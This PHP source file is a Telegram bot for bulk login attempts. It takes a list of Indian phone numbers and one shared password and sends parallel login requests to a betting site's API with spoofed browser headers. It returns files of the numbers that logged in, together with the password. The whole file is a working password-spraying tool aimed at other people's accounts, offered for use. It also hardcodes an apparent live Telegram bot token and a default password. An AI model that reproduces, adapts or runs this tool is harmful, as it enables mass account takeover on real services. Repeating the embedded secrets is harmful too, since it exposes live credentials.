<?php
/**
 * Bulk Number Login Bot
 * - Login API: https://click21.hurry2.net/api/user-login
 * - Refer Link: https://www.fairplay.click
 * - Accepts password (or default) + numbers .txt file (or pasted text)
 * - Live terminal counting with pagination & cancel
 * - Exports login.txt and unlogin.txt + exact counts
 */

define('BOT_TOKEN', '9197260980:AAFyA_EQrNXPTF-YPSahOgz8ydFNkJVfDTo');
define('API_BASE', 'https://api.telegram.org/bot' . BOT_TOKEN . '/');
define('ADMIN_ID', 8447852036);
define('DATA_DIR', __DIR__ . '/login_bot_data');

define('SITE_REFER_URL', 'https://www.fairplay.click');
define('SITE_LOGIN_API', 'https://click21.hurry2.net/api/user-login');
define('DEFAULT_PASSWORD', 'Imran9719');

define('PAGE_SIZE', 50);
define('BATCH_SIZE', 25);
define('PROGRESS_INTERVAL', 1.2);

@mkdir(DATA_DIR, 0755, true);
ignore_user_abort(true);
set_time_limit(0);
@ini_set('memory_limit', '-1');

if (!defined('BOT_LIB_ONLY')) {
    header('Content-Type: application/json');
    echo '{"ok":true}';
    if (function_exists('fastcgi_finish_request')) fastcgi_finish_request();
    else { while (ob_get_level()) ob_end_flush(); flush(); }
}

function loadJson($name, $default = []) {
    $p = DATA_DIR . '/' . $name;
    if (!file_exists($p)) return $default;
    $fp = @fopen($p, 'r'); if (!$fp) return $default;
    flock($fp, LOCK_SH); $d = stream_get_contents($fp);
    flock($fp, LOCK_UN); fclose($fp);
    $j = json_decode((string)$d, true);
    return $j === null ? $default : $j;
}

function saveJson($name, $data) {
    $p = DATA_DIR . '/' . $name;
    $fp = @fopen($p, 'c+'); if (!$fp) return false;
    flock($fp, LOCK_EX); ftruncate($fp, 0); rewind($fp);
    fwrite($fp, json_encode($data, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE));
    fflush($fp); flock($fp, LOCK_UN); fclose($fp);
    return true;
}

function tg($method, $params = []) {
    static $ch = null; if ($ch === null) $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => API_BASE . $method,
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($params),
        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
        CURLOPT_TIMEOUT => 15, CURLOPT_CONNECTTIMEOUT => 4,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return json_decode((string)curl_exec($ch), true);
}

function utf16_len($s) {
    if (function_exists('mb_convert_encoding')) return (int)(strlen(mb_convert_encoding($s, 'UTF-16LE', 'UTF-8')) / 2);
    return strlen($s);
}

function math_font($t) {
    static $m = null;
    if ($m === null) {
        $m = [];
        for ($i = 0; $i < 26; $i++) {
            $m[chr(65 + $i)] = mb_chr(0x1D63C + $i, 'UTF-8');
            $m[chr(97 + $i)] = mb_chr(0x1D656 + $i, 'UTF-8');
        }
    }
    return strtr($t, $m);
}

function build_parts($parts, $bold = true, $uc = true, $bq = true) {
    $text = ''; $ents = []; $off = 0;
    foreach ($parts as $p) {
        $disp = (string)$p[0]; $etype = $p[2] ?? null;
        $isUrl = (bool)preg_match('#https?://#i', trim($disp));
        $isPhoneOnly = (bool)preg_match('#^[6-9]\d{9}$#', trim($disp));
        $skipStyle = $isUrl || $isPhoneOnly || $etype;
        if ($uc && !$skipStyle) $disp = mb_strtoupper($disp, 'UTF-8');
        if (!$skipStyle) $disp = math_font($disp);

        $len = utf16_len($disp);
        if ($etype) $ents[] = ['type' => $etype, 'offset' => $off, 'length' => $len];
        elseif ($bold && $disp !== '') $ents[] = ['type' => 'bold', 'offset' => $off, 'length' => $len];
        $text .= $disp; $off += $len;
    }
    if ($bq && $text !== '') $ents[] = ['type' => 'blockquote', 'offset' => 0, 'length' => utf16_len($text)];
    return [$text, $ents];
}

function send_premium($chat_id, $parts, $kb = null, $bq = true) {
    [$text, $ents] = build_parts($parts, true, true, $bq);
    $p = ['chat_id' => $chat_id, 'text' => $text, 'entities' => $ents, 'disable_web_page_preview' => true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('sendMessage', $p);
}

function edit_premium($chat_id, $mid, $parts, $kb = null) {
    [$text, $ents] = build_parts($parts, true, true, true);
    $p = ['chat_id' => $chat_id, 'message_id' => $mid, 'text' => $text, 'entities' => $ents, 'disable_web_page_preview' => true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('editMessageText', $p);
}

function sendDocument($chat_id, $filePath, $caption = '') {
    $ch = curl_init(API_BASE . 'sendDocument');
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => [
            'chat_id' => $chat_id,
            'document' => new CURLFile($filePath, 'text/plain', basename($filePath)),
            'caption' => $caption, 'parse_mode' => 'HTML',
        ],
        CURLOPT_TIMEOUT => 60, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return json_decode((string)curl_exec($ch), true);
}

function mainMenuKeyboard() {
    return [
        'keyboard' => [
            [['text' => math_font('START BULK LOGIN'), 'style' => 'success']],
            [['text' => math_font('SET PASSWORD'), 'style' => 'primary'], ['text' => math_font('CANCEL'), 'style' => 'danger']],
        ],
        'resize_keyboard' => true,
    ];
}

function cancelKeyboard() {
    return ['keyboard' => [[['text' => math_font('CANCEL'), 'style' => 'danger']]], 'resize_keyboard' => true];
}

function getState($uid) { $s = loadJson('states.json', []); return $s[$uid] ?? null; }
function setState($uid, $st) { $a = loadJson('states.json', []); $a[$uid] = $st; saveJson('states.json', $a); }
function clearState($uid) { $a = loadJson('states.json', []); unset($a[$uid]); saveJson('states.json', $a); }

function getUserPass($uid) {
    $p = loadJson('passwords.json', []);
    return $p[$uid] ?? DEFAULT_PASSWORD;
}
function setUserPass($uid, $pass) {
    $p = loadJson('passwords.json', []);
    $p[$uid] = (string)$pass;
    saveJson('passwords.json', $p);
}

function extractNumbersFromText($raw) {
    $lines = preg_split('/\r\n|\r|\n/', (string)$raw);
    $unique = [];
    foreach ($lines as $line) {
        $t = trim($line);
        if ($t === '') continue;
        if (preg_match('/^(?:\+91|91|0)?([6-9]\d{9})$/', $t, $m)) {
            $unique[$m[1]] = true;
        }
    }
    return array_keys($unique);
}

function downloadFileText($fileId) {
    $info = tg('getFile', ['file_id' => $fileId]);
    $filePath = $info['result']['file_path'] ?? '';
    if ($filePath === '') return null;
    $url = 'https://api.telegram.org/file/bot' . BOT_TOKEN . '/' . ltrim($filePath, '/');
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 30,
        CURLOPT_CONNECTTIMEOUT => 8, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    $body = curl_exec($ch);
    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    return ($code === 200 && $body !== false) ? (string)$body : null;
}

function buildLoginHandle($phone, $password) {
    $ch = curl_init(SITE_LOGIN_API);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'userid' => $phone,
            'mobile' => $phone,
            'password' => $password,
            'country_code' => '91',
            'login_type' => 'mobile',
            'refer_url' => SITE_REFER_URL,
        ]),
        CURLOPT_HTTPHEADER => [
            'Content-Type: application/json',
            'Accept: application/json, text/plain, */*',
            'Authorization: Bearer null',
            'User-Agent: Mozilla/5.0 (Linux; Android 12; SM-A5560) AppleWebKit/537.36',
            'Origin: ' . SITE_REFER_URL,
            'Referer: ' . SITE_REFER_URL . '/login',
        ],
        CURLOPT_TIMEOUT => 12,
        CURLOPT_CONNECTTIMEOUT => 5,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return $ch;
}

function isLoginSuccessResponse($httpCode, $rawBody) {
    if ($httpCode !== 200 || !$rawBody) return false;
    $j = json_decode($rawBody, true);
    if (!is_array($j)) return false;

    if (!empty($j['error']) || !empty($j['errors'])) return false;
    if (isset($j['success']) && $j['success'] === false) return false;
    if (isset($j['status']) && ($j['status'] === false || (int)$j['status'] === 0)) return false;

    if (
        !empty($j['success']) ||
        !empty($j['token']) ||
        !empty($j['access_token']) ||
        !empty($j['data']['token']) ||
        !empty($j['data']['access_token']) ||
        !empty($j['data']['userid']) ||
        !empty($j['data']['user']['id']) ||
        !empty($j['user']['id'])
    ) {
        return true;
    }

    if (isset($j['status']) && ((string)$j['status'] === '200' || strtolower((string)$j['status']) === 'success')) {
        return true;
    }

    return false;
}

function computePages($total) {
    $pages = [];
    for ($i = 0; $i < $total; $i += PAGE_SIZE) {
        $pages[] = [$i, min($i + PAGE_SIZE, $total)];
    }
    return empty($pages) ? [[0, 0]] : $pages;
}

function getTermState($uid) { return loadJson('term_' . $uid . '.json', null); }
function setTermState($uid, $s) { saveJson('term_' . $uid . '.json', $s); }

function termParts($state, $pageIdx, $final = false) {
    $items = $state['items'] ?? [];
    $total = $state['total'] ?? 0;
    $done = $state['done'] ?? 0;
    $logged = $state['logged_in'] ?? 0;
    $unlogged = $state['unlogged'] ?? 0;
    $cancelled = !empty($state['cancelled']);

    $pages = computePages($total);
    $totalPages = count($pages);
    $pageIdx = max(0, min($totalPages - 1, $pageIdx));
    [$start, $end] = $pages[$pageIdx];
    $pNum = $pageIdx + 1;

    $elapsed = max(0, time() - ($state['started_at'] ?? time()));
    $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);

    $parts = [];
    $parts[] = ['⚡', null];
    $parts[] = [" BULK LOGIN CHECKER [⏱ $timerStr] — PAGE $pNum/$totalPages\n", null];
    $parts[] = ["━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📊', null]; $parts[] = [" TOTAL: $total | ", null];
    $parts[] = ['✅', null]; $parts[] = [" LOGIN: $logged | ", null];
    $parts[] = ['❌', null]; $parts[] = [" UNLOGIN: $unlogged\n\n", null];

    for ($i = $start; $i < $end; $i++) {
        $row = $items[$i] ?? null;
        if (!$row) continue;
        $st = $row['status'] ?? 'pending';
        $parts[] = ['•', null];
        $parts[] = [" " . $row['phone'] . " ", null];
        if ($st === 'login') $parts[] = ["✅ LOGIN\n", null];
        elseif ($st === 'unlogin') $parts[] = ["❌ UNLOGIN\n", null];
        elseif ($st === 'checking') $parts[] = ["🔄 CHECKING...\n", null];
        else $parts[] = ["⏳ PENDING\n", null];
    }

    $parts[] = ["\n━━━━━━━━━━━━━━━━━━\n", null];
    $parts[] = ['📈', null]; $parts[] = [" PROGRESS: $done/$total\n", null];
    $parts[] = ['🏁', null]; $parts[] = [$cancelled ? " CANCELLED\n" : ($final ? " COMPLETE\n" : " RUNNING...\n"), null];
    return $parts;
}

function termKeyboard($pageIdx, $totalPages, $final = false) {
    $rows = [];
    if ($totalPages > 1) {
        $nav = [];
        if ($pageIdx > 0) $nav[] = ['text' => math_font('PREV'), 'callback_data' => 'lp:' . ($pageIdx - 1), 'style' => 'primary'];
        if ($pageIdx < $totalPages - 1) $nav[] = ['text' => math_font('NEXT'), 'callback_data' => 'lp:' . ($pageIdx + 1), 'style' => 'primary'];
        if ($nav) $rows[] = $nav;
    }
    if (!$final) $rows[] = [['text' => math_font('CANCEL'), 'callback_data' => 'lcancel', 'style' => 'danger']];
    return $rows ? ['inline_keyboard' => $rows] : null;
}

function renderTerm($uid, $final = false, $force = false) {
    static $last = 0.0;
    if (!$final && !$force && (microtime(true) - $last) < PROGRESS_INTERVAL) return;
    $last = microtime(true);
    $s = getTermState($uid);
    if (!$s || empty($s['msg_id'])) return;
    $pg = (int)($s['current_page'] ?? 0);
    $totalPages = count(computePages($s['total'] ?? 0));
    $pg = max(0, min($totalPages - 1, $pg));
    $isEnd = $final || !empty($s['completed']) || !empty($s['cancelled']);
    edit_premium($s['chat_id'], $s['msg_id'], termParts($s, $pg, $isEnd), termKeyboard($pg, $totalPages, $isEnd));
}

function runBulkLogin($uid, $chat_id, $phones, $password) {
    $items = [];
    foreach ($phones as $ph) {
        $items[] = ['phone' => $ph, 'status' => 'pending'];
    }
    $total = count($items);
    $totalPages = count(computePages($total));

    $term = [
        'chat_id' => $chat_id,
        'uid' => $uid,
        'total' => $total,
        'done' => 0,
        'logged_in' => 0,
        'unlogged' => 0,
        'current_page' => 0,
        'items' => $items,
        'msg_id' => null,
        'cancelled' => false,
        'completed' => false,
        'started_at' => time(),
    ];

    $sent = send_premium($chat_id, termParts($term, 0, false), termKeyboard(0, $totalPages, false));
    if (!empty($sent['ok'])) $term['msg_id'] = $sent['result']['message_id'];
    setTermState($uid, $term);

    $indices = array_keys($items);
    foreach (array_chunk($indices, BATCH_SIZE) as $chunk) {
        $cur = getTermState($uid);
        if (!empty($cur['cancelled'])) {
            $term = $cur;
            break;
        }

        foreach ($chunk as $idx) {
            $term['items'][$idx]['status'] = 'checking';
        }
        setTermState($uid, $term);
        renderTerm($uid, false, false);

        $mh = curl_multi_init();
        $hs = [];
        foreach ($chunk as $idx) {
            $hs[$idx] = buildLoginHandle($term['items'][$idx]['phone'], $password);
            curl_multi_add_handle($mh, $hs[$idx]);
        }

        $active = null;
        do {
            $mrc = curl_multi_exec($mh, $active);
            if ($active) curl_multi_select($mh, 0.1);
        } while ($active && $mrc === CURLM_OK);

        foreach ($hs as $idx => $ch) {
            $body = (string)curl_multi_getcontent($ch);
            $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_multi_remove_handle($mh, $ch);
            curl_close($ch);

            if (isLoginSuccessResponse($code, $body)) {
                $term['items'][$idx]['status'] = 'login';
                $term['logged_in']++;
            } else {
                $term['items'][$idx]['status'] = 'unlogin';
                $term['unlogged']++;
            }
            $term['done']++;
        }
        curl_multi_close($mh);

        setTermState($uid, $term);
        renderTerm($uid, false, false);
    }

    $term['completed'] = true;
    setTermState($uid, $term);
    renderTerm($uid, true, true);

    $loginNums = [];
    $unloginNums = [];
    foreach ($term['items'] as $row) {
        if ($row['status'] === 'login') $loginNums[] = $row['phone'];
        elseif ($row['status'] === 'unlogin') $unloginNums[] = $row['phone'];
    }

    if (!empty($loginNums)) {
        $fLogin = DATA_DIR . '/login_' . $uid . '_' . time() . '.txt';
        file_put_contents($fLogin, implode("\n", $loginNums) . "\n");
        sendDocument($chat_id, $fLogin, "✅ <b>Login Numbers (" . count($loginNums) . ")</b>\n🔑 Password: <code>" . htmlspecialchars($password, ENT_QUOTES, 'UTF-8') . "</code>");
        @unlink($fLogin);
    }

    if (!empty($unloginNums)) {
        $fUnlogin = DATA_DIR . '/unlogin_' . $uid . '_' . time() . '.txt';
        file_put_contents($fUnlogin, implode("\n", $unloginNums) . "\n");
        sendDocument($chat_id, $fUnlogin, "❌ <b>Unlogin Numbers (" . count($unloginNums) . ")</b>");
        @unlink($fUnlogin);
    }

    send_premium($chat_id, [
        ['📊', null], [" FINAL LOGIN REPORT\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📱', null], [" TOTAL NUMBERS: " . count($items) . "\n", null],
        ['✅', null], [" LOGIN: " . count($loginNums) . "\n", null],
        ['❌', null], [" UNLOGIN: " . count($unloginNums) . "\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard());
}

if (!defined('BOT_LIB_ONLY')) {
    $raw = file_get_contents('php://input');
    $upd = json_decode((string)$raw, true);
    if (!$upd) exit;

    if (isset($upd['callback_query'])) {
        $cb = $upd['callback_query'];
        $uid = $cb['from']['id'] ?? 0;
        $chat_id = $cb['message']['chat']['id'] ?? 0;
        $mid = $cb['message']['message_id'] ?? 0;
        $data = $cb['data'] ?? '';

        if (strpos($data, 'lp:') === 0) {
            $pg = (int)substr($data, 3);
            $s = getTermState($uid);
            if ($s) {
                $totalPages = count(computePages($s['total'] ?? 0));
                $pg = max(0, min($totalPages - 1, $pg));
                $s['current_page'] = $pg;
                setTermState($uid, $s);
                $isEnd = !empty($s['completed']) || !empty($s['cancelled']);
                edit_premium($chat_id, $mid, termParts($s, $pg, $isEnd), termKeyboard($pg, $totalPages, $isEnd));
            }
            tg('answerCallbackQuery', ['callback_query_id' => $cb['id'], 'text' => '📄 Page ' . ($pg + 1)]);
            exit;
        }

        if ($data === 'lcancel') {
            $s = getTermState($uid);
            if ($s) {
                $s['cancelled'] = true;
                $s['completed'] = true;
                setTermState($uid, $s);
                renderTerm($uid, true, true);
            }
            clearState($uid);
            tg('answerCallbackQuery', ['callback_query_id' => $cb['id'], 'text' => '🛑 Cancelled']);
            exit;
        }

        tg('answerCallbackQuery', ['callback_query_id' => $cb['id']]);
        exit;
    }

    if (isset($upd['message'])) {
        $msg = $upd['message'];
        $uid = $msg['from']['id'] ?? 0;
        $chat_id = $msg['chat']['id'] ?? 0;
        $text = trim((string)($msg['text'] ?? ''));
        $doc = $msg['document'] ?? null;
        if (!$uid || !$chat_id) exit;

        if ($text === '/start') {
            clearState($uid);
            $pass = getUserPass($uid);
            send_premium($chat_id, [
                ['🚀', null], [" BULK NUMBER LOGIN BOT\n\n", null],
                ['🔑', null], [" CURRENT PASSWORD: ", null], [$pass, null, 'code'], ["\n", null],
                ['🔗', null], [" REFER SITE: ", null], [SITE_REFER_URL, null], ["\n\n", null],
                ["1. 'SET PASSWORD' SE PASSWORD BADLEIN (YA DEFAULT USE KAREIN)\n", null],
                ["2. 'START BULK LOGIN' DABAKAR NUMBERS KI .TXT FILE YA LIST BHEJEIN", null],
            ], mainMenuKeyboard());
            exit;
        }

        if ($text === math_font('CANCEL') || mb_strtoupper($text, 'UTF-8') === 'CANCEL' || $text === '/cancel') {
            $s = getTermState($uid);
            if ($s && empty($s['completed'])) {
                $s['cancelled'] = true; $s['completed'] = true;
                setTermState($uid, $s); renderTerm($uid, true, true);
            }
            clearState($uid);
            send_premium($chat_id, [['❌', null], [' CANCELLED.', null]], mainMenuKeyboard());
            exit;
        }

        if ($text === math_font('SET PASSWORD') || $text === 'SET PASSWORD') {
            setState($uid, ['step' => 'awaiting_pass']);
            send_premium($chat_id, [['🔑', null], [" NAYA PASSWORD BHEJEIN:", null]], cancelKeyboard());
            exit;
        }

        if ($text === math_font('START BULK LOGIN') || $text === 'START BULK LOGIN') {
            setState($uid, ['step' => 'awaiting_numbers']);
            send_premium($chat_id, [
                ['📂', null], [" NUMBERS KI .TXT FILE BHEJEIN YA NUMBERS PASTE KAREIN\n\n", null],
                ["PASSWORD USE HOGA: ", null], [getUserPass($uid), null, 'code'],
            ], cancelKeyboard());
            exit;
        }

        $st = getState($uid);
        if ($st) {
            if (($st['step'] ?? '') === 'awaiting_pass' && $text !== '') {
                setUserPass($uid, $text);
                clearState($uid);
                send_premium($chat_id, [['✅', null], [" PASSWORD SAVED: ", null], [$text, null, 'code']], mainMenuKeyboard());
                exit;
            }
            if (($st['step'] ?? '') === 'awaiting_numbers') {
                $rawContent = '';
                if (!empty($doc['file_id'])) {
                    $dl = downloadFileText($doc['file_id']);
                    if ($dl === null) {
                        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                        exit;
                    }
                    $rawContent = $dl;
                } elseif ($text !== '') {
                    $rawContent = $text;
                }

                $phones = extractNumbersFromText($rawContent);
                if (empty($phones)) {
                    send_premium($chat_id, [['❌', null], [' KOI VALID 10-DIGIT NUMBER NAHI MILA.', null]], cancelKeyboard());
                    exit;
                }

                clearState($uid);
                runBulkLogin($uid, $chat_id, $phones, getUserPass($uid));
                exit;
            }
        }
    }
}
